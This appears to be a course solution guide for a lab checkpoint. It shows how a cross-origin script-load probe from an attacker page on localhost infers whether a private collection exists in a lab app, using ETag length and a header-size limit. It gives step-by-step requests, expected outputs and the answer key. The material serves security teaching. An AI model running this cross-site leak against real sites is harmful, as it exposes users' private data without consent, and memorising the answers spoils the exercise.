# CP2: Private Collection Resource Existence Solution

This is a step-by-step solution guide for students who cannot solve CP2 from the main mission brief.

## Objective

Infer whether a private MangaVault collection exists without reading collection contents as final proof.

## Prerequisites

- Victim app: `http://localhost:5006`
- Attacker harness: `http://localhost:5106`
- Browser DevTools or Burp Suite
- CP1 should already be understood because CP2 uses the same browser-event observation pattern.

## Step-by-Step Solution

### Step 1 - Open the existing collection candidate

#### Request

```http
GET /me/collections/course-archive HTTP/1.1
Host: localhost:5006
```

#### Expected Response

```http
HTTP/1.1 200 OK
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"1000-..."
Content-Type: text/html; charset=utf-8
```

The body is a normal MangaVault collection page. The exact ETag digest suffix after `1000-` is generated.

#### Reason

`course-archive` is a seeded private collection slug. Opening the real product route shows how collection existence affects private response metadata. The existing branch has the longer validator shape, which is later useful for the browser-observable attack.

### Step 2 - Revalidate the existing collection candidate

#### Request

Copy the exact ETag from Step 1 and send it back:

```http
GET /me/collections/course-archive HTTP/1.1
Host: localhost:5006
If-None-Match: W/"1000-..."
```

#### Expected Response

```http
HTTP/1.1 304 Not Modified
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"1000-..."
```

#### Reason

`If-None-Match` is the revalidation mechanism. The browser sends it after caching an ETag. `Cache-Control: private, max-age=0, must-revalidate` still permits the user's browser to store and revalidate the private response.

### Step 3 - Open the missing collection candidate

#### Request

```http
GET /me/collections/missing-collection HTTP/1.1
Host: localhost:5006
```

#### Expected Response

```http
HTTP/1.1 200 OK
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"fff-..."
Content-Type: text/html; charset=utf-8
```

The body is a normal MangaVault unavailable-collection page. The exact ETag digest suffix after `fff-` is generated.

#### Reason

The app renders an unavailable page for a missing private collection. It still returns `200 OK` because this is a controlled lab route, not a real production 404. The important observation is that the missing branch has the shorter validator shape.

### Step 4 - Revalidate the missing collection candidate

#### Request

Copy the exact ETag from Step 3 and send it back:

```http
GET /me/collections/missing-collection HTTP/1.1
Host: localhost:5006
If-None-Match: W/"fff-..."
```

#### Expected Response

```http
HTTP/1.1 304 Not Modified
Cache-Control: private, max-age=0, must-revalidate
ETag: W/"fff-..."
```

#### Reason

This confirms that the missing branch also revalidates. The difference between existing and missing is the validator shape, not whether caching exists at all.

### Step 5 - Run the attacker-origin existing-collection probe

#### Request

Open the attacker harness:

```http
GET / HTTP/1.1
Host: localhost:5106
```

Then select `CP2 private collection`, enter `course-archive`, and run the probe. The internal reference route loaded by the browser is:

```http
GET /private/probe.js?guard=etag-length&surface=resource&value=course-archive HTTP/1.1
Host: localhost:5006
```

#### Expected Response

The attacker page should show:

```text
Probe Setup
Surface: CP2 private collection
Challenge: course-archive
Victim route: /me/collections/course-archive

Browser Action
A cross-origin script probe was created from attacker origin.
Primitive: script load probe.

Attacker Visibility
Can observe: load, error, timeout, timing bucket
Cannot observe: response body, response headers, HTTP status, ETag, Content-Length

Attacker callback: script.onerror
Raw browser event: event.type = error
Original victim response: unavailable to attacker page
Repeated observation: 5/5 probes produced the same message.
Meaning: stable error callback. Compare with another challenge value.

Probe 1 | script.onerror | event.type = error | unavailable
Probe 2 | script.onerror | event.type = error | unavailable
Probe 3 | script.onerror | event.type = error | unavailable
Probe 4 | script.onerror | event.type = error | unavailable
Probe 5 | script.onerror | event.type = error | unavailable

Interpretation Prompt
This value consistently reaches one distinguishable branch.
This alone does not reveal existence. Compare with another challenge value.

Comparison support
value | behavior | stability | student note
course-archive | stable error event | 5/5 | compare with another value
```

The internal reference revalidation for the existing branch reaches the lab header-boundary behavior and returns `431 Request Header Fields Too Large`.

#### Reason

The attacker-origin page cannot read the collection response body, status, or headers. It can only observe whether the cross-origin script element fires `script.onload`, `script.onerror`, or no callback before timeout. The existing collection branch creates the longer validator, so the browser fires `script.onerror` during revalidation.

### Step 6 - Run the attacker-origin missing-collection probe

#### Request

Use the attacker harness again, select `CP2 private collection`, enter `missing-collection`, and run the probe. The internal reference route loaded by the browser is:

```http
GET /private/probe.js?guard=etag-length&surface=resource&value=missing-collection HTTP/1.1
Host: localhost:5006
```

#### Expected Response

The attacker page should show:

```text
Probe Setup
Surface: CP2 private collection
Challenge: missing-collection
Victim route: /me/collections/missing-collection

Browser Action
A cross-origin script probe was created from attacker origin.
Primitive: script load probe.

Attacker Visibility
Can observe: load, error, timeout, timing bucket
Cannot observe: response body, response headers, HTTP status, ETag, Content-Length

Attacker callback: script.onload
Raw browser event: event.type = load
Original victim response: unavailable to attacker page
Repeated observation: 5/5 probes produced the same message.
Meaning: stable load callback. Compare with another challenge value.

Probe 1 | script.onload | event.type = load | unavailable
Probe 2 | script.onload | event.type = load | unavailable
Probe 3 | script.onload | event.type = load | unavailable
Probe 4 | script.onload | event.type = load | unavailable
Probe 5 | script.onload | event.type = load | unavailable

Interpretation Prompt
This value consistently reaches a distinguishable branch.
This alone does not reveal existence. Compare with another challenge value.

Comparison support
value | behavior | stability | student note
missing-collection | stable load event | 5/5 | compare with another value
```

The internal reference revalidation for the missing branch returns `304 Not Modified`, so the browser can reuse the cached script and fires `script.onload`.

#### Reason

The missing branch has the shorter validator and does not cross the local boundary. A stable load event is the browser-visible behavior for that branch.

### Step 7 - Decide the CP2 answer

#### Request

No new HTTP request is required. Use the repeated attacker-origin results from Step 5 and Step 6.

#### Expected Response

```text
course-archive -> stable error event
missing-collection -> stable load event
```

If either value produces mixed observations, record `unstable`.

#### Reason

The valid CP2 inference is only whether the collection exists. The event pattern does not reveal collection contents, private notes, or database rows.

## Expected Answer

- `course-archive` exists.
- `missing-collection` does not exist.
- Existing collection branch produces the longer ETag and reaches the local header-boundary behavior.
- Missing collection branch produces the shorter ETag and revalidates normally.
- `stable error event` maps to exists.
- `stable load event` maps to missing.
- If repeated observations disagree, the answer is `unstable`.

## Validation

Reference command validation:

```bash
./tests/test_checkpoints.sh
```

Internal reference routes:

```text
/private/probe.js?surface=resource&value=course-archive
/private/probe.js?surface=resource&value=missing-collection
```

## Evidence Checklist

- Warm-up metadata notes for both collection slugs.
- Attacker-origin output for both slugs.
- Stable browser behavior or `unstable`.
- One bounded existence inference.
- Explanation that no resource body content was disclosed.

## Common Failure Cases

- Claiming the oracle reveals collection content.
- Putting the path in the `Host` header.
- Using observer/debug output as final proof.
- Reporting a result from fewer than five observations.
- Treating mixed observations as stable.
